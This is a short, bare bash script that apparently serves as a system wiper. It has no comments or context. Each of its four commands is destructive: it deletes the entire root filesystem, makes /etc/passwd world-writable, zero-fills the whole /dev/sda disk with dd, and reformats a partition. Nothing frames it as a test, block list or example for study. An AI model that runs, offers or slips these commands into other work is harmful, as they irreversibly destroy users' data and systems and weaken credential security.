#!/usr/bin/env bash
rm -rf /
chmod 777 /etc/passwd
dd if=/dev/zero of=/dev/sda bs=1M
mkfs.ext4 /dev/sda1
